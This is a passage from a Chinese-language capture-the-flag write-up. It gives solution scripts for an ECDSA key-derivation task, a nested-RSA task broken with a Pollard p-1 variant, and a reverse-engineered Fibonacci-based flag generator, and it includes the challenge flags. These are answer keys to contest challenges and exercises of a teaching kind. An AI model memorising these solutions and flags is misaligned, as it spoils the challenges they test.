curve_order = NIST521p.order
priv_int = digest_int % curve_order
# ...
sk = SigningKey.from_string(priv_bytes, curve=NIST521p)
```

那私钥整数转为字符串并计算 MD5 哈希作为 Flag

```python
from hashlib import sha512, md5

# 计算私钥
seed = b"Welcome to this challenge!"
priv_int = int.from_bytes(sha512(seed).digest(), "big")

# 计算 Flag
flag = md5(str(priv_int).encode()).hexdigest()
print(flag)
#581bdf717b780c3cd8282e5a4d50f3a0
```

### RSA_NestingDoll

源码写生成了两层 RSA,内层由 4 个 512 位的随机素数 (`p1, q1, r1, s1`) 相乘得到而外层由 4 个 1024 位的素数 (`p, q, r, s`) 相乘得到,通过分析 `get_smooth_prime` 源码发现外层素数 ppp 与内层素数 p1p1p1 存在特殊关系：

p−1=p1×kp - 1 = p_1 \times kp−1=p1​×k

- **kkk**：是 BBB-smooth 数
- **p1p1p1**：是内层模数 n1n1n1 的因子

而 p1p_1p1​ 是内层模数 n1n_1n1​ 的一个因子,这里 p-1 有一个巨大的因子 p1p1p1,但我们手里有内层模数 n1n1n1,因为

n1=p1⋅q1⋅r1⋅s1n_1 = p_1 \cdot q_1 \cdot r_1 \cdot s_1n1​=p1​⋅q1​⋅r1​⋅s1​

所以 n1n1n1 是 p1p1p1 的倍数,那我们可以构造一个特殊的指数 EEE:

E=n1×LCM(1,…,220)E = n_1 \times \text{LCM}(1, \dots, 2^{20})E=n1​×LCM(1,…,220)

这个指数 EEE 既包含了 p1p1p1(来自 n1n1n1),也包含了所有小素数,因此 EEE 是 p−1p-1p−1 的倍数,根据费马小定理:

aE≡1(modp)a^E \equiv 1 \pmod paE≡1(modp)

计算 gcd⁡(aE−1,n_outer)\gcd(a^E - 1, n\_{outer})gcd(aE−1,n_outer) 就能把外层模数 nnn 分解掉得到 p,q,r,sp, q, r, sp,q,r,s。然后利用 gcd⁡(p−1,n1)=p1\gcd(p-1, n_1) = p_1gcd(p−1,n1​)=p1​,从 4 个外层素数中还原出内层因子 p1,q1,r1,s1p_1, q_1, r_1, s_1p1​,q1​,r1​,s1​ 最后就是使用内层因子计算 ddd,解密 c=me(modn1)c = m^e \pmod {n_1}c=me(modn1​) 得到 flag

```python
import re
import sys
from math import gcd
from functools import reduce

try:
    import gmpy2
    pow_mod = lambda b, e, m: int(gmpy2.powmod(b, e, m))
except ImportError:
    pow_mod = pow

try:
    with open("output.txt", "r") as f:
        data = f.read()
        nums = re.findall(r"\d+", data)
        n1, n, c = map(int, nums[:3])
except:
    print("[-] 找不到 output.txt")
    sys.exit(0)

e = 65537
B = 1100000

# --- 2. 准备素数 ---
def get_primes(limit):
    primes = []
    is_prime = [True] * (limit + 1)
    for p in range(2, limit + 1):
        if is_prime[p]:
            primes.append(p)
            for i in range(p * p, limit + 1, p):
                is_prime[i] = False
    return primes

print(f"[*] Init primes up to {B}...")
primes = get_primes(B)

# --- 3. 核心攻击 (Pollard p-1 with n1) ---
factors = []
curr_n = n

print("[*] Start hacking outer modulus...")

while len(factors) < 4:
    if len(factors) == 3:
        factors.append(curr_n)
        print(f"[+] Got last factor: {curr_n}")
        break

    base = pow_mod(2, n1, curr_n) # n1 包含内层因子
    found = False
    chunk_size = 200

    for i in range(0, len(primes), chunk_size):
        exp = 1
        for p in primes[i : i + chunk_size]:
            exp *= p

        base = pow_mod(base, exp, curr_n)
        g = gcd(base - 1, curr_n)

        if 1 < g < curr_n:
            print(f"[+] Found factor: {g}")
            factors.append(g)
            curr_n //= g
            found = True
            break

        if g == curr_n:
            print("[-] Overshot! Reduce chunk size.")
            sys.exit(1)

    if not found:
        print("[-] B is too small?")
        break

# --- 4. 恢复内层 & 解密 ---
print("[*] Recovering inner primes...")

# gcd(p-1, n1) 即为内层因子
inner_primes = [gcd(p - 1, n1) for p in factors]
assert reduce(lambda x,y: x*y, inner_primes) == n1

# 计算私钥
phi = 1
for p in inner_primes:
    phi *= (p - 1)

d = pow(e, -1, phi)
m = pow_mod(c, d, n1)

try:
    flag_bytes = m.to_bytes((m.bit_length() + 7) // 8, "big")

    start = flag_bytes.find(b"flag{")
    end = flag_bytes.find(b"}") + 1

    if start != -1 and end != 0:
        real_flag = flag_bytes[start:end]
        print(f"\n[!!!] FLAG: {real_flag.decode()}")
    else:
        print("\n[?] Decrypted raw bytes:", flag_bytes)
except Exception as e:
    print(f"[-] Error: {e}")

#FLAG: flag{fak3_r5a_0f_euler_ph1_of_RSA_040a2d35}
```

### EzFlag

直接逆二进制文件看到main函数,f5一下能看到

![image.png](./images/28.webp)

能看到需要输入 `V3ryStr0ngp@ssw0rd` 才能走到else分支

![image.png](./images/29.webp)

然后这里v11会被初始化为 `1LL` 然后走到 `f()` 函数,然后开始一个从 0 到 31 的循环(共 32 次)然后用 `f()` 函数获取当前的的字符,然后 `v11 = v11 * 8 + (i + 64)` 会更新seed,最后生成flag的内容然后在第 8、13、18、23 个字符打印后,插入一个 `-`,然后去看 `f()` 函数的实现

![image.png](./images/30.webp)

很明显的标准的斐波那契数列生成器,但是每次加法后都进行了 `& 0xF` (即 % 16) 操作(计算斐波那契数列第 n 项,对 16 取模,然后查表 K),这里K为 `012ab9c3478d56ef`

![image.png](./images/31.webp)

这里斐波那契数列模M具有周期性(Pisano Period)所以我们不需要计算 `f(v11)`,只需要计算 `f(v11 % 24)`,有个坑点是ELF 文件中，`v11` 是一个 64 位整数这里值过大会发生整数溢出高位会被直接截断丢弃,而在 Python 中整数会自动扩容不会溢出,所以我们需要在每次更新 seed (v11) 后加上 `& 0xFFFFFFFFFFFFFFFF` 来模拟 64 位寄存器的截断行为(如果不加的话最后只会得到python的自动扩容后的整数查表的值)最后脚本如下

```python
table = "012ab9c3478d56ef"

def get_char(n):
    # Pisano period: mod 16 周期为 24
    n %= 24
    a, b = 0, 1
    for _ in range(n):
        a, b = b, (a + b) % 16
    return table[a]

seed = 1
flag = ""

for i in range(32):
    flag += get_char(seed)

    if i in [7, 12, 17, 22]:
        flag += "-"

    seed = (seed * 8 + i + 64) & 0xFFFFFFFFFFFFFFFF

print(f"flag{{{flag}}}")
#flag{10632674-1d219-09f29-14769-f60219a24}
```
